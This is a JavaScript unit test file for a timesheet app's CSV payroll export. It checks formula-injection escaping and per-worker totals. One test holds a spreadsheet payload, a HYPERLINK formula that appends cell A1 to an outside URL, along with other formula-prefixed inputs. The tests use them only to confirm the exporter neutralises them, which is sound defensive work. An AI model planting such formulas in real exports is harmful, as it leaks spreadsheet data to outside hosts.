// Unit tests for the CSV export. Run with `npm test`.

import { test } from 'node:test';
import assert from 'node:assert/strict';

import { csvCell, payrollRows } from '../js/export.js';
import { buildShifts, monthSummary } from '../js/timesheet.js';

test('a cell that Excel would run as a formula is neutralised', () => {
  assert.equal(csvCell('=HYPERLINK("https://x/?"&A1)'), `"'=HYPERLINK(""https://x/?""&A1)"`);
  assert.equal(csvCell('+1+2'), "'+1+2");
  assert.equal(csvCell('@SUM(A1)'), "'@SUM(A1)");
  assert.equal(csvCell('-x'), "'-x");
});

test('numbers, durations and plain text are left alone', () => {
  assert.equal(csvCell('-1:30'), '-1:30');
  assert.equal(csvCell('7,5'), '7,5');
  assert.equal(csvCell('Entró antes'), 'Entró antes');
  assert.equal(csvCell(null), '');
  assert.equal(csvCell('a;b'), '"a;b"');
});

test('payroll file: one row per person with totals, absences and open corrections', () => {
  const local = (d, h) => new Date(2026, 10, d, h).toISOString();
  const luis = { id: 'luis', name: 'Luis', role: 'worker', schedule: 'full', weeklyHours: 40 };
  const marta = { id: 'marta', name: 'Marta', role: 'worker', schedule: 'part', weeklyHours: 20 };
  const { shifts } = buildShifts([
    { id: 'p1', workerId: 'luis', type: 'clock_in', at: local(9, 9), status: 'original' },
    { id: 'p2', workerId: 'luis', type: 'clock_out', at: local(9, 19), status: 'original' },
  ], new Date(2026, 10, 30));
  const absences = [{ id: 'a1', workerId: 'marta', kind: 'sick_leave', fromDate: '2026-11-03', toDate: '2026-11-04', cancels: null }];
  const { header, rows } = payrollRows([
    { worker: luis, summary: monthSummary(luis, shifts, '2026-11', absences), openCorrections: 1 },
    { worker: marta, summary: monthSummary(marta, [], '2026-11', absences), openCorrections: 0 },
  ]);
  assert.equal(rows.length, 2);
  assert.equal(header.length, rows[0].length);
  const col = (name) => header.indexOf(name);
  assert.equal(rows[0][col('trabajador')], 'Luis');
  assert.equal(rows[0][col('dias_trabajados')], 1);
  assert.equal(rows[0][col('horas_trabajadas')], '10:00');
  assert.equal(rows[0][col('correcciones_abiertas')], 1);
  assert.equal(rows[1][col('dias_baja')], 2);
  assert.equal(rows[1][col('horas_trabajadas')], '0:00');
});
